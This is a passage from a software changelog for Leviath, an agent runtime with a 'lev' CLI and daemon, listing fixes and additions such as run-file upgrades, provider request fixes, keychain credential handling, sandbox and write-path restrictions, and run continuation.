  regions, so the next stage knows they hold nothing.
- A `fan_out` call whose `agent` names the stage its fan-out already runs gets
  that stage. It was read as an installed blueprint of the same name, which
  does not exist, so every worker failed to spawn.
- `leviath_core::text::snippet_around` takes any radius. A radius near
  `usize::MAX` overflowed the window's end, and release builds keep overflow
  checks, so it panicked where it should stop at the end of the text.
- A run's context history credits each stage with what it wrote on its way
  out. A stage's last output is stored in the same step that moves the run
  on, so it was listed under the next stage, and when that stage cleared it,
  as a stage that filters images does, it showed under no stage at all: the
  images a stage drew were missing from it in the dashboard and the Lair.
  That step is now listed under the stage that wrote it, then under the
  stage it entered, for runs already on disk as well as new ones.
- Run files written by alpha builds in the earlier run file layout read
  again. The daemon upgrades each one in place when it starts, saving the
  run in the home's backup first and keeping the file as it was in the
  run's `legacy/` folder as `run.v2.lvr`. The run reads back exactly as it
  did, and one that cannot be upgraded is left as it was and listed in
  `runs.unconverted`.
- A run converted from an older release keeps the files of each step. Every
  step of its history lists the stored parts its context had held by then,
  with their type, name and region, where only the last step listed any.
  The conversion's report and the run's log also say how many old journal
  records it could not read and what it left out of each step's context.
- A completion webhook survives a restart of `lev serve`. A server records
  each delivery once it is over, and one that starts sends every finished
  run that still owes a webhook: a retry the last server was waiting on,
  and a run that finished while no server was running. The delivery id is
  unchanged, so a receiver drops a repeat.
- A fan-out to a worker blueprint that is not installed is refused at
  spawn, with every other problem in the request, and `lev validate` reports
  it as `fanout-worker-missing`. It used to pass every check and fail each
  worker only after the stages before the fan-out had run and been paid for.
- A script tool that called `eval` was compiled by an engine without the
  sandbox's rules, so the ban on `eval` never applied to it. Every Rhai
  engine is now made by one constructor, and a test holds every crate to it.
- The run file's stage plan keeps the chosen model as one value, and names
  the stage's reply cap `reply_cap`, apart from the model's own maximum.
  Run files written by alpha builds in the earlier layout are upgraded when
  the daemon starts (see below). Spec paths for a stage's provider read
  `stages.<stage>.model.provider`.
- A daemon event recorder that falls behind numbers the events it lost, so
  the gap shows in the sequence instead of the stream looking whole.
- The docs say a retried model call can be billed twice, and no longer
  claim interrupted tool batches replay exactly once.
- `lev timeline` counted a tool that finished while its run was parked (an
  approval prompt, children it started) as tool time for the whole wait, and
  the wait as waiting too, so the parts added up to more than the wall clock:
  one real run showed an hour of tools and an hour of waiting in an hour.
  The tool's time now ends where the wait began. A run said to be waiting
  twice over is waiting from the first time. A converted run whose old
  journal kept no status history shows its waits too, read off the status
  each of its steps recorded; 0.6.4 counted that time as "other".
- A task handed to a blueprint that takes no input at all was refused with
  "give it its inputs with --input", which it has none of. It now says how to
  declare a task input, as 0.6.4 said how to add a task region.
- `docs/schema/openapi.json` named schemas and responses it did not define
  (`AgentResultResp`, `Error`, `BadRequest`, `BadGateway`), which a generated
  client refuses. Every `$ref` now resolves, and a test holds it so.
- A question waiting on a person (`ask_user_*`, `present_for_review`,
  `edit_document`) was lost when the daemon restarted: recovery gave the call
  an `[error] interrupted` result meant for tools with side effects, and a
  model that did not ask again carried on without the answer. The batch is
  now dispatched again with its finished calls carried over, so the question
  comes back in `lev interactions` and the run waits on it. Its request id is
  new and never repeats one the run drew before the restart. A run restored
  in a later stage also asks, and is permissioned, as that stage rather than
  its first.
- A "No" on a `confirm` interaction point approved the stage. It now aborts
  the run unless a list or directive names "No".
- A stage's taint audit file held the entries of every stage before it, and a
  restart lost the entry written just before it. Each stage's file now holds
  its own entries, once each, across restarts.
- A `notify_spend_usd` threshold below $0.000001 never fired. Any positive
  threshold now fires once it is crossed.
- A daemon started while a gateway was unreachable (OpenRouter behind a proxy
  that was down) came up with an empty model list, skipped every bare model
  name as "not served", and ran every stage on `fallback_model`, with only a
  warning in daemon.log. It never read the list again until a restart.
  - A list that cannot be read at start is now answered from the copy in
    `model_capabilities.json`, so runs start on the models their stages name.
    The live list is asked for in the background (five seconds, backing off
    to a minute) and replaces the copy when it comes back.
  - With no copy, a model the gateway could not be asked about is "cannot
    tell", not "no". A run resumed after a restart is held, listed as paused
    on the gateway's list, and resumes by itself once the list is read,
    rather than being marked failed. A new run is refused at spawn with a
    message naming the model and the gateway, and the list is asked for again
    before every spawn.
  - Every list is read again every six hours, so a new model is served
    without a restart.
  - Library: `Provider::catalog_unread`; `ProviderRegistry::prime_unread`,
    `prime_named`, `restore_from_cache`, `save_primed` and `unread_catalogs`;
    `WorldHost::hold_for_catalog`; `is_unread_catalog_refusal`. An embedded
    `AgentWorld` reads an unread list before each spawn.
- Every Gemini tool call went out with empty arguments. The Interactions API
  now streams a call's arguments as `arguments_delta` text, which was
  dropped, so the model was told "path is a required property" on every call.
  The text is now joined and read when the call ends, and the older object
  pieces still merge.
- A Gemini 3.5 model that said something before calling a tool had its next
  request refused with "Model turns with thought summaries must start with a
  thought block". The thought that signs a turn's calls is now handed back
  first in that turn, ahead of its text, and once for calls that share it.
- With file uploads on, an OpenAI request that named an uploaded image was
  refused with "Expected image type ... but got none". OpenAI reads an
  image's format from its file name, and a part named after an artifact
  (`image`) or not named at all was uploaded with no extension. Uploads now
  end in an extension the mime registry gives the part's type.
- Audio sent to Muse Spark inline could be dropped by Meta unread, with a
  200 and no error
  ([meta-model-cookbook#59](https://github.com/meta-models/meta-model-cookbook/issues/59)).
  Muse Spark audio now always goes as an uploaded file named by id. An
  audio part that cannot be uploaded (uploads off, zero data retention, a
  failed upload) is not sent: the model gets its stand-in with the reason.
- A Bedrock inference profile for India (`in.anthropic.claude-opus-5`) was
  read as a model id of its own and missed its card's limits. `in` is now a
  profile prefix beside `us`, `eu`, `apac` and the rest.
- Through OpenRouter, a Claude model named with a dotted version
  (`anthropic/claude-opus-4.8`) or from the Claude 5 line was sent a
  temperature it refuses when the gateway's listing could not be read.
- A streamed reply whose server-sent events ended their lines in `\r\n`, or
  wrote `data:` without the space after the colon, was read as nothing, so
  the reply stalled or came back empty. Anthropic, OpenAI, Codex, xAI, Grok,
  Meta, Gemini, OpenRouter, OpenAI-compatible endpoints and Rhai script
  providers now read events the way the spec writes them, and a script
  provider gets an event with several `data:` lines whole.
- `lev mcp login` sent an MCP server's configured headers (an `x-api-key`,
  say) on to another host when the server redirected there, and the token
  and registration requests followed such a redirect too. They now stop at a
  redirect off the server's origin. Fetching the OAuth metadata still
  follows one, but only to https, or http on loopback.
- With `[security] credential_store = "keychain"`, an MCP server's token that
  expired mid-session could not be refreshed: the refresh read the token file,
  which holds no keychain grants. It now reads and writes the keychain.
- An MCP server started over stdio is stopped when its connection is dropped
  without being closed, rather than left running.
- `lev mcp login` panicked when it could not open a loopback port for the
  browser to return to, as in a sandbox with no network, or could not accept
  the browser's connection. It now says so and exits with an error.
- `read_files` returned every file whole, however large. Each file is now
  capped at 256 KiB with the note `read_file` adds, and `read_file` reads no
  further into a file than it shows. A file that is not text and is over
  `[mime] max_part_bytes` is refused before it is read, and one that reports
  no size, such as `/dev/urandom`, is read no further than that limit. The
  file tools no longer read and write on the daemon's async threads, where a
  large file stalled every other run.
- A model call that carried stored images, audio or video read each one from
  disk on one of the daemon's async threads, holding up other runs' work
  while it read. Those reads now happen on the blocking pool, as uploads
  already did.
- `lev serve` read and wrote files on its async threads for most of what it
  manages, over both GraphQL and REST. A slow disk or a keychain prompt held
  up other requests meanwhile. That work now runs on the blocking pool, as
  MCP servers already did. It covers:
  - yolo profiles, scripts, mime rows, tools and the folder picker;
  - the offline and live doctor, and the update plan;
  - installing, checking and removing blueprints;
  - a run's record, logs, files, stored parts, artifacts and result;
  - pausing, resuming, cancelling and deleting runs, and messages;
  - starting runs with attached files, exports and searches inside runs;
  - provider sign-in, sign-out, checks and quota readings;
  - completion webhooks.
- With `[security] credential_store = "keychain"`, `lev doctor`, `GET
  /api/providers` and the GraphQL provider fields showed a Codex or Grok
  sign-in as signed out: they read the grant file, which under the keychain
  only names the providers. They now read the keychain, as `lev auth status`
  does.
- After `config.toml` was saved, the next `lev serve` request re-read and
  parsed it on an async thread. In the daemon this happened on the loop
  every run waits on: on each 30-second re-drive, on each resume and before
  placing each run. Each of those also re-read `mime_types.toml`, rebuilt
  the mime registry and re-checked the taint policy's files. With keys in
  the OS keychain, a save could leave every run waiting on a keychain
  prompt. The file is now checked off those threads: before each spawn and
  each `lev serve` request, and every two seconds by a daemon watcher. The
  loop only installs what was already read.
- A provider upload that failed was tried again on every model call and
  every retry, so a gateway without file storage cost each call a refused
  upload. One that never answered used up the call's whole timeout, so the
  request was never sent. After a failure, that provider's parts now go
  inline for ten minutes without asking. An upload also gets at most half
  the time left for the call.
- In the agent editor, a path between two stages could only be opened with
  the mouse. `{` and `}` now step through the paths. In the inspector,
  Backspace removes a row, as the help always said.
- With a container sandbox, a run with a command seed was refused: the
  seed's container took the run's name and was never removed. A run that
  was live when the daemon restarted came back held for the same reason.
  `lev daemon stop` also left every live run's container running. Now a
  seed removes its container, a run removes any container left under its
  name before starting its own, and shutdown removes every container a run
  still holds.
- Removing a finished run's containers held up every other run while
  Docker worked. Starting a sandbox, running a seed command and reading an
  unloaded run's file each held one of the daemon's threads. All of these
  now run in the background.
- An MCP server reached over HTTP that streamed its reply failed the request
  when the network split a character (an accented letter, CJK text, an
  emoji) across two reads. The halves are now joined, as the model providers
  already did.
- `lev add` and `lev remove` panicked on a machine with no home directory and
  no `LEVIATH_HOME`. They now report it.
- `[rate_limits.ollama]` was accepted and never applied. Ollama now honours it
  like every other provider, and the docs list each provider that takes one.
- `LEVIATH_DUMP_REQUEST_DIR` was documented as writing every provider's
  requests; it writes Anthropic's, and the docs now say so.
- A layout's `eviction_order` was checked and then ignored. When the context
  is full, the regions it names now give up entries first, each emptied in
  turn, before the rest of their kind; a stage with its own layout uses that
  layout's order. `lev validate` warns (`eviction-order-unevictable`) when
  it names a region that is never evicted, such as a pinned one.
- A full context window made room only in blueprints that set
  `[graph] compaction`. Every other run, including the bundled
  `sprite-to-3d`, `image-to-model`, `text-to-image-to-model` and
  `model-to-animated-model`, sent the whole window and failed with "Token
  limit exceeded" once it no longer fit. Every run now clears its clearable
  regions and trims its temporary and custom ones oldest-first when the
  window is 90% full, as the context docs describe; summarizing compacting
  regions still needs a compaction model.
- Two processes embedding the runtime over one state directory could mint
  the same run id, from a counter each started at zero, and write into one
  run's directory. Every run id now ends in 48 random bits, as `lev`'s
  always did.
- A taint gate rule in `~/.config/leviath/rules/` that does not compile was
  silently never matched. It is now reported once when the rules load, and
  each rule is compiled once rather than on every gated call.
- With `[security] credential_store = "keychain"`, the Meshy API key stayed
  in `config.toml` in plaintext: saving the config kept it there, `lev auth
  migrate` never moved it, and `lev auth status` did not list it. It now
  moves to the OS credential store with every other provider key.
- With `[security] credential_store = "keychain"`, the dashboard's MCP
  screen and `lev serve`'s MCP routes read MCP logins from `mcp-auth.json`
  alone, so a server signed in with `lev mcp login` showed as logged out, and
  a login from either wrote its refresh token to that file in plaintext.
  `lev mcp test` sent no keychain-held token either. All of them now read
  and write logins through the keychain. A login file that will not load, or
  a keychain that cannot be reached, no longer hides your MCP servers: the
  dashboard's MCP screen and `lev serve`'s listings show every server, not
  logged in, and say why. A login refuses rather than replace that file with
  one holding only the new login, which lost every other server's.
- With `[security] credential_store = "keychain"`, `lev mcp logout`, `lev mcp
  remove` and removing a server from the dashboard or `lev serve` left the
  server's refresh token in the keychain. It is now deleted, and logging out
  again clears one already left there.
- The agent editor's tool chooser lists the servers that need no login when
  the keychain cannot be reached, as a run does.
- With `LEVIATH_HOME` set, `lev policy` and the daemon still used the
  `policy.toml` and `rules/` in your own config directory, so a redirected
  home (a test, a sandbox, a second install) shared your taint policy. They
  now sit beside that home's `config.toml`; without `LEVIATH_HOME` nothing
  moves. The Docker image sets `LEVIATH_HOME=/data`, so its policy is now
  `/data/.leviath/policy.toml`: when a policy sits at the platform path and
  the home has none, lev logs a warning naming both, so move it. A machine
  with no config or home directory gets an error from `lev policy` instead of
  a panic.
- The daemon shuts down cleanly on SIGTERM, which launchd, systemd and
  `kill` send, as it already did on Ctrl-C. SIGTERM used to end it on the
  spot.
- The dashboard's stage graph shows a stage that ran for two hours as
  `2h0m`, not `120m0s`.
- On the dashboard's new-run screen, an input with a default starts empty
  and shows the blueprint's default in grey, such as the reviewer's `diff`.
  Left empty, the input is not sent and the run takes the default from the
  blueprint. The default was typed into the field, so anything you typed was
  added to the end of it.

### Added

- `leviath-core` region entries can be sticky: `RegionEntry::sticky`,
  `Region::upsert_by_key_sticky` and `Region::set_sticky`. No eviction takes
  a sticky entry, whether a keyed region's LRU, a sliding window's roll-off,
  a full window's cascade or a clearable region's wipe. A write that could
  only fit by evicting one fails with an error that says so.
- `RegionEntry::seq`, a per-region write counter that orders keyed
  eviction exactly. `Region::restamp_recency` rebuilds it for entries loaded
  from a store that keeps none, as a resumed run does.
- `leviath_core::tool_routing`: routing a tool result into a region by tool
  name, capping it, storing it with the truncated fallback, and the pointer
  text left in the conversation. The runtime routes every result through
  it, so a program calling a model itself shows the same text a run does.
- `leviath_core::context::conversation` and `assemble_context`: a
  `sliding_window` region laid out as provider-neutral turns, with tool
  results paired and merged. `leviath-providers` converts them with
  `Message::from` and `ContentBlock::from_conversation`, and the runtime
  builds its requests that way.
- A finished run can be continued with a new message. `lev run continue
  <run> "<message>"`, GraphQL `continueRun { runId, text, attachments,
  region }` and `POST /api/runs/{id}/continue` send a complete, failed or
  cancelled run back to the stage `[graph] continue_at` names (the entry
  stage by default). It works again as a new segment, with its own cost,
  answer and artifacts. `Run.segments` and `GET /api/runs/{id}/segments`
  list every segment, earlier answers included, and the run's own answer is
  the latest segment's. Each region says what it carries over with
  `on_continue = "keep" | "clear" | "compact" | "reseed"`. Unset, a
  `temporary` or `clearable` region clears and every other kind keeps.
  `compact` summarizes with the graph's compaction model before the message
  lands, whatever the region's size, replacing every turn it held, tool
  calls included. A continuation whose compaction model no provider here
  serves is refused, and a summary that fails empties the region rather
  than carrying it. `reseed` runs the region's seed again. The answer comes once
  the step that reopened the run is in its file, so a continuation survives
  a daemon restart. A second continuation of the same run while one is
  starting is a conflict. `lev run fork`, `spawnRun(source: { continueFrom
  })` and `"fork": true` start a new run carrying a finished run's context
  instead, and leave the finished run as it is. `Run.continuable`,
  `Blueprint.continueStage` and each region's `onContinue` report it, and
  the `run_continued` frame (`RunContinuedEvent`) says a segment started,
  announced as `runs.continue` and `events.run_continued`. `lev validate`
  prints where a run continues and what each region keeps, and refuses a
  `continue_at` that names no stage, a `reseed` with no seed, and a
  `compact` with no compaction model. Run files keep layout 8.
- GraphQL `catalog` rows carry `pricing`, from the same price file and
  `[model_capabilities]` rates a run on that provider is billed by, so offers
  from a provider not set up here can be ranked.
- GraphQL `ModelPricingOutput` carries `unit`, the price of a media model
  billed per image, second of video, hour of audio, million characters or
  music clip (`usd`, `unit`, `label`). Veo, Sora, Muse Image, Lyria and the
  text-to-speech models report what they cost instead of only token rates.
- `Provider::lists_model` in `leviath-providers`: whether a list the provider
  holds names a model, as opposed to `serves_model`, which also answers from
  a family name. Defaults to `serves_model`.
- `routing.on_unmatched` in a blueprint, for the graph or one stage. Set to
  `"fail"`, a routing answer that names no stage, asked twice, ends the run
  with an error that names the stage and quotes the answer, instead of
  taking the first edge. The stage's work is kept, and its `error` edge and
  retries are not used. The default, `"first_edge"`, is the fallback runs
  already take. Run files keep their layout: a run file already on disk
  reads and resumes as before.

- GraphQL `Run.treeStatus` adds up spend and working time over the whole
  sub-agent tree, so a client no longer pages every run below a fan-out to
  total it. `cost` follows the REST tree routes: `costUsd` is null once any
  run below has an unpriced call, `costPricedUsd` and `unpricedCalls` still
  add up, and `costIsExact` holds only when every run's figure is exact.
  `workingSecs` is every run's working time added up, in agent-seconds, and
  `workingNow` counts the runs whose clock is running, so a live total can
  tick without asking again. `GET /api/runs/{id}/tree-status` gains
  `subtree_working_secs` on every node. Both surfaces compute these in one
  walk, so they cannot disagree.

- An output can be judged by a tool: `validator_tool = { tool, content_arg,
  args }` on a graph's or a stage's output names a tool the stage is given,
  which Leviath calls with each submission after the format, schema and Rhai
  checks and before the artifacts. It answers `{"ok": true}` or
  `{"ok": false, "reason": "..."}`, and a refusal reaches the model as the
  `submit_output` result, so the same stage fixes its answer. A tool that
  cannot answer follows `on_validator_error` and is named in the run's
  `flags.broken_scripts`. The call goes out on the tool lane, so a slow check
  never holds back another run, and a stage that ends on its answer ends once
  the verdict is in. It answers to the stage's `tool_permissions`, the
  launch's `allow` and the taint gate; a tool the stage is not given, or one
  set to `deny` or `ask`, refuses the spawn, and nobody is ever prompted for
  it. A restart while it judges asks it again, so it must be read-only and
  idempotent. A caller's different format retires it with the validator.
  `lev validate` lists it as `validator-tool`, GraphQL takes it as
  `OutputShapeWrite.validatorTool` (`ValidatorToolWrite`) and serves it on
  both output types, and the blueprint, spawn-request and run-file schemas
  describe it. The run file keeps layout 8.
- **Library.** `leviath-core` gains the provider-neutral half of context
  assembly, so a program that calls a model API itself can lay out its
  context the way a run does without depending on `leviath-runtime` or
  `leviath-providers`. `leviath_core::context` renders regions as system
  blocks (labels, chunking, volatility order, cache hints, the message
  breakpoint) and lifts their stored parts; `assemble_system` is the whole
  system side. `leviath_core::mime::hydrate` decides per stored part whether
  a model is sent its bytes, its text or its stand-in, from a plain list of
  input mime patterns. `SystemBlock` moved there (still re-exported as
  `leviath_providers::SystemBlock`), and `leviath_providers::mime` re-exports
  `Family`, `family_of`, `data_uri` and `HydrationReport` from it. What a
  run sends does not change.
- **Library.** `leviath_core::mime::parse_pattern` checks a mime pattern
  (`image/png`, `image/*`, `*/*`) by the rule the registry reads its keys
  with, and returns a `MimePattern` whose `matches` answers as
  `MimeType::matches` does. The registry now reads its keys through it; what
  it accepts does not change.

- `lev schema blueprint` prints the JSON Schema of an `agent.toml` with
  this machine's tool, MCP tool and provider names added as completions,
  and `--write` saves it as `~/.leviath/agent.schema.json`. `lev setup`,
  `lev mcp add` and `lev mcp remove` rewrite that file, and `lev mcp test`
  adds the tools a server lists as `<server>__<tool>`. The names are
  suggestions only, so the schema accepts every blueprint `lev validate`
  accepts. Point Taplo or Even Better TOML at it to get completion and
  checks while editing; see "Editor setup" in the blueprint docs.

- A stage can inherit the shared context layout and add regions to it with
  `add`, a table of region definitions keyed by name:
  `add = { scratch = { kind = "pinned", budget = "10%" } }`, or
  `[graph.stages.add.scratch]`. It composes with `hide`, and `hide = ["x"]`
  beside `add.x` gives one shared region a definition of its own for that
  stage. `add` beside the stage's own `layout`, an added name the shared
  layout already declares but the stage does not hide, and an always-visible
  region are refused when the blueprint loads. Reading the blueprint folds
  `add` into the stage's layout, so `lev validate`, the API, the dashboard
  and the runtime all see the merged regions, budgets are checked as for any
  stage layout, and the run file layout does not change.
- `effort = "low" | "medium" | "high"` on a stage's model block: one
  provider-neutral reasoning effort that each provider sends in its own
  field, per request, so a fallback on another provider gets its own
  spelling or nothing. OpenAI and OpenRouter, Meta, Codex, xAI and Grok send
  `reasoning.effort`, Anthropic `output_config.effort`, Bedrock Claude's
  field or Nova 2's `reasoningConfig`, and Gemini 3 `thinking_level`. A
  model with no such control is sent nothing, and a level a model does not
  take moves to the nearest one it does. The stage's routing call carries
  the same field, which keeps Anthropic's cached prompt. The run file
  layout does not change, and existing run files read as before.
- `Provider::effort_extra` (`leviath-providers`) spells an effort for a
  model, and `leviath_core::Effort` names the three levels. Anthropic's
  listing now fills `LearnedModel::reasoning_efforts` from
  `capabilities.effort`, and OpenRouter's records an empty list for a model
  listed without the `reasoning` parameter.
- `[tool_credentials]`: secrets script tools read by name, such as the
  `BRAVE_API_KEY` the bundled `web_search` uses. Store and remove them
  through the config API with `toolCredentials` on GraphQL `updateConfig`
  or `tool_credentials` on `PUT /api/config` (both admin writes). A read
  lists the names only, never a secret. A tool's `env_var("NAME")` asks this
  table before the daemon's environment, on every call, so a stored key
  reaches a running run with no restart and needs no `[security]
  allow_env_vars` entry. The values follow `[security] credential_store`
  like the provider keys. `lev doctor` counts a stored `BRAVE_API_KEY` as a
  working search setup, and `lev rage` scrubs the table.
- `installBundledTool` (GraphQL) and `POST /api/tools/bundled/{name}`
  install a tool the bundled agents ship, such as `web_search` or
  `web_fetch`, into `~/.leviath/tools/` from the copy inside the binary.
  Every agent and every inline graph can then be granted it, with no
  research agent installed. The answer says whether the global copy was
  installed, already current, or replaced, and a current copy is not
  rewritten. Both need `lev serve --allow-admin`. `bundledTools` and
  `GET /api/tools/bundled` list what can be installed and whether each copy
  is current, with no flag. `tools.install_bundled` in `capabilities` says
  the build serves them.

- `InferenceResponse::content_is_reasoning` (`leviath-providers`): set when
  an OpenAI-shaped reply's text is the model's reasoning standing in for an
  empty answer, so a caller that needs one exact answer can refuse it.
- GraphQL `catalog` lists every model this build knows about, on providers
  this machine has not configured too. Each row carries `inputTypes`,
  `outputTypes`, `isConfigured` and its provider's `auth` kind, so a client
  can name the provider to connect for a model nothing here serves. It is
  read from the tables built into the binary and asks no provider anything.
  Announced as the `models.catalog` capability.
- `write_paths`: globs, relative to the workdir, that a stage's writes must
  match. Set them under `[graph]`, on a stage (which only narrows the
  graph's), or on a spawn request's `launch` (GraphQL `LaunchWrite.writePaths`).
  `write_file`, `edit_file`, `context_export`, a part `submit_output` writes
  to disk as an artifact, `shell` redirects, and a script tool's `write_file`
  and `shell()` redirects outside them are refused before they run, whatever
  the permissions say, and the refusal names the globs. Paths are judged as
  written and as symlinks resolve them. A program `shell` runs (`cp`, `mv`,
  `tee`) is not checked, only the redirects on its line. An existing file
  with another hard link is refused on Unix. A run whose stage cannot be
  read refuses `context_export` and produced-artifact writes. Child runs and fan-out
  workers inherit the write paths in force where their parent was, under any
  of their own. `lev validate` refuses a glob that leaves the workdir, and
  warns when a stage with write paths can still run `shell`
  (`write-paths-shell`) or call MCP tools (`write-paths-mcp`), which those do
  not cover. GraphQL `BlueprintOutput.writePaths`, a stage's `writePaths`
  and `LaunchPolicyOutput.writePaths` read them back.
- `lev stages` has a `RESUB` column, and every stage record (`lev stages
  --json`, the run file and GraphQL's run-file state) a `resubmissions`
  count: the `submit_output` calls a stage made after a visit to it already
  held an answer. Run files move to layout 8; layout 2 to 7 files are
  upgraded at daemon start, with no resubmissions counted.

- Shared context regions: runs on one project can see what the others plan
  to change while they work. A graph declares a keyed region named
  `shared_intents`, and runs spawned with the same
  `delivery.metadata["leviath.context_scope"]` share it. Each run owns one
  record under its run id, written with `context_write` under any key and
  cleared with `context_delete`; other runs' records are read-only. A copied
  record carries its writer's taint. A run's record leaves the others when
  it finishes, and a restart rebuilds the copies. A run with no scope shares
  nothing. The run file layout does not change.

- `lev serve --workdir-root` can be given more than once. A spawn or a dry
  run (`validateSpawn`, `POST /api/runs/validate`) is accepted when its
  workdir sits under any one of the roots, so one server can take runs in a
  task workspaces folder and in a project folder alike. `GET /api/fs/dirs`
  and GraphQL `Directory` gain `roots`, every root in force, and `Directory`
  gains `root`, the one the listed directory sits under. The new
  `fs.workdir_roots` capability announces it. A refused path now names the
  roots it fell outside.
- `launch.allow_questions` on a spawn request (GraphQL
  `launch.allowQuestions`, `lev run --allow-questions`) splits what an
  unattended run waives: tool approvals, checkpoints and the taint gate go
  ahead as `unattended` says, while the model keeps `ask_user_*`,
  `edit_document` and `present_for_review`, and a question waits for a
  person as in an attended run: until it is answered, unless `[limits]
  interaction_timeout_secs` is set, which unattended callers should set.
  There is no built-in cap. Sub-agents and fan-out workers
  of such a run keep their questions too. Denied tools, `outside_workdir =
  "deny"` and `write_paths` still refuse. `--no-remote-yolo` allows it,
  since it only asks a person more. Nothing changes for an attended run.
- A dry run's summary (`lev run --check`, `POST /api/runs/validate`,
  `validateSpawn`) carries `auto_answers` (GraphQL `autoAnswers`) and
  `attention`, a line saying who answers the run's prompts, such as
  "approvals waived; questions still reach the user". `lev run --check`
  prints it as `prompts:`.
- `mode = { interactive = { idle_timeout_secs = 900 } }`: how long an
  interactive stage waits for the next message before it moves on. With no
  limit it waits for as long as it takes, except in a run nobody is
  watching (a run that answers its own questions, as `--yolo` without
  `--allow-questions` does, or a sub-agent or fan-out worker), which waits
  120 seconds.
- `endConversation` (GraphQL) and `POST /api/runs/{id}/end-conversation`
  end an interactive stage's conversation, so it moves on through its
  ordinary transition and a final stage completes the run.
- `lev ps` says how many runs wait for a message, and `lev dash` shows such
  a run as your turn, with `[i]` to reply.
- `lev msg <run> --end` ends an interactive stage's conversation, after the
  message when one is given.
- GraphQL `runEvents` and `machineEvents` take `since` and `serverInstance`.
  `lev serve` keeps its last 4096 frames (`[serve] event_replay_frames`), and
  a resumed subscription replays the kept ones above `since` before going
  live, with nothing missed or repeated between. A stale `serverInstance`, or
  a `since` older than what is kept, opens with an `EventsDroppedEvent`.
  `spawnRun` answers `seq` and `serverInstance`, and so does
  `POST /api/runs` (`seq`, `server_instance`), so a client that spawns and
  then subscribes gets the run from its first frame. Announced as the
  capabilities `graphql.subscriptions.replay` and
  `graphql.subscriptions.keepalive`.
- `lev serve` announces the capability `spawn.request`: the typed spawn
  request on `POST /api/runs`, `POST /api/runs/validate`,
  `GET /api/schema/spawn-request` and GraphQL `spawnRun` and `validateSpawn`.
  A client checks it before sending that shape, since an older server rejects
  it with errors about unknown fields.
- `build` on `GET /api/config` and GraphQL `config { server { build } }`: the
  short git hash the server was built from, or `v<version>` without git. A
  build made between releases still reports the last release's
  `api_version`, and this tells the two apart.
- `cargo xtask version` refuses a bump that moves only the patch number while
  `## Unreleased` holds a `**Breaking` entry. Below 1.0 the minor number has to
  move. CI runs the same check on a PR that moves the version, as
  `cargo xtask version --check-bump <previous>`.
- Tool-call start frames carry the call's arguments, cut to fit 4 KiB, with
  `arguments_truncated` saying when they were cut: `tool_call_started` on
  `/ws`, `ToolCallStartedEvent.arguments` on GraphQL, and
  `WorldEvent::ToolCallStarted` for embedders. Capability
  `events.tool_arguments`.
- An `output_submitted` frame (`OutputSubmittedEvent`,
  `WorldEvent::OutputSubmitted`) when a `submit_output` call is accepted, or
  an output stage's produced files are taken as its answer, so the answer
  shows before the run ends. Its content is cut to 16 KiB on the frame.
  Capability `events.output_submitted`.
- An `interaction_settled` frame (`InteractionSettledEvent`,
  `WorldEvent::InteractionSettled`) when an ask is answered, times out, is
  cancelled or is refused. Capability `events.interaction_settled`.
- `edge` and `reason` on GraphQL's `StageTransitionedEvent`, as `/ws` already
  sends them.
- `--daemon <attach|ensure|replace>` on `lev serve`, `lev agent-client`,
  `lev run`, `lev doctor`, `lev dash` and `lev daemon start`, with
  `LEVIATH_DAEMON` as the fallback for hosts that cannot add flags. `attach`
  uses a running daemon whatever its build and never starts or replaces
  one; with none running it exits non-zero and starts nothing.
- `lev daemon status --json` prints the daemon's pid, executable and build,
  this `lev`'s build, how the two stand, and whether a command would replace
  the daemon. It never prints a token.
- The daemon reports its executable path in its handshake. GraphQL
  `DaemonStatus.exe` and `DaemonIdentity.exe` carry it, null from an older
  daemon.
- `lev serve --exit-on-stdin-eof`: the server stops, as on SIGTERM, when
  its stdin reaches its end. A host that runs it with a piped stdin no longer
  leaves an orphaned server behind when it crashes. Off by default; without
  it stdin is never read.
- `lev serve --shutdown-grace-secs <SECS>`: how long requests in flight may
  take to finish once the server is asked to stop. Default 10.
- `lev serve --json`: stdout carries only JSON lines. The daemon's start-up
  comes as `daemon_starting` lines (`step`, `done`, `total`, `detail`), then
  `daemon_ready`, and a replaced or started daemon as `daemon_replacing` and
  `daemon_spawned`. Once listening, a `ready` object names the bound URL, the
  server's pid, version, build and `server_instance`, and the daemon's pid,
  version and build. A server that fails to start ends with an `error` line
  whose `code` is `config_invalid`, `token_missing`, `bind_failed`,
  `tls_invalid`, `daemon_unavailable`, `ready_file_failed` or
  `internal_error`. Without the flag, stdout is the one line of prose it
  was.
- `lev serve --ready-file <PATH>`: the same `ready` object, written
  owner-only in one step once the server listens and removed when it stops
  cleanly. It works with or without `--json`.
- `leviath_sys::spawn_detached`: `configure_detached` and spawn, retrying
  inside the starter's job on Windows when breakaway is refused.
- Two built-in search tools that run in-process, so nothing is executed.
  `search_files` searches file contents and returns `path:line: text`
  lines, with optional `glob`, `regex`, `case_insensitive`,
  `context_lines` and `max_results`. `glob` lists the paths matching a
  pattern such as `src/**/mod.rs`. Both skip what `.gitignore`, `.ignore`
  or a leading dot hides unless `include_ignored` is set. `search_files`
  skips binary files, and both cap their output with a note saying so.
  Every root and every file goes through the fence `read_file` has, so
  `[read_paths]` grants apply and a symlink pointing outside is skipped.
  Both default to `allow` and count as inbound reads for taint tracking.
  The bundled coder (0.3.1) and researcher (0.6.2) grant them, and the
  coder's prompts prefer them to `grep`.
- `lev approvals safe --check "<command>"` explains, key by key, whether a
  shell line runs without a prompt, and names any path outside the workdir.
- The daemon reports its working directory in its handshake.
  `lev daemon status --json` prints it as `cwd`, and GraphQL
  `DaemonStatus.cwd` and `DaemonIdentity.cwd` carry it, null from an older
  daemon.
- `delivery.idempotency_key` on a spawn request (GraphQL
  `delivery.idempotencyKey`): 1 to 128 letters, digits, `.`, `_`, `:` or
  `-`. The daemon starts one run per key on the machine. The same request
  sent again answers with the first run's id and `deduplicated: true`, and
  starts no second run, `agent_spawned` frame or webhook. A different
  request under the key is refused with a `conflict` naming the run that
  holds it, and a request sent while the first is still starting waits for
  its answer. A refused spawn claims nothing, and deleting the run frees
  its key. The key is kept in the run's record, so it survives a daemon
  restart. Announced as the `spawn.idempotency` capability, only while the
  daemon keeps keys. The control client retries a keyed spawn after a
  dropped connection, as it does a read. `RunOutput.spec.delivery` shows a
  run's `idempotencyKey`. A run refused after its record was written is
  marked `refused-at-start` in its directory and holds no key.
- `limits.spawn_timeout_secs` on `GET /api/config` and in GraphQL
  `config.server`.
- Claude Opus 5.5, Sonnet 5.5 and Haiku 5.5 on Anthropic
  (`claude-opus-5-5`, `claude-sonnet-5-5`, `claude-haiku-5-5`), Bedrock
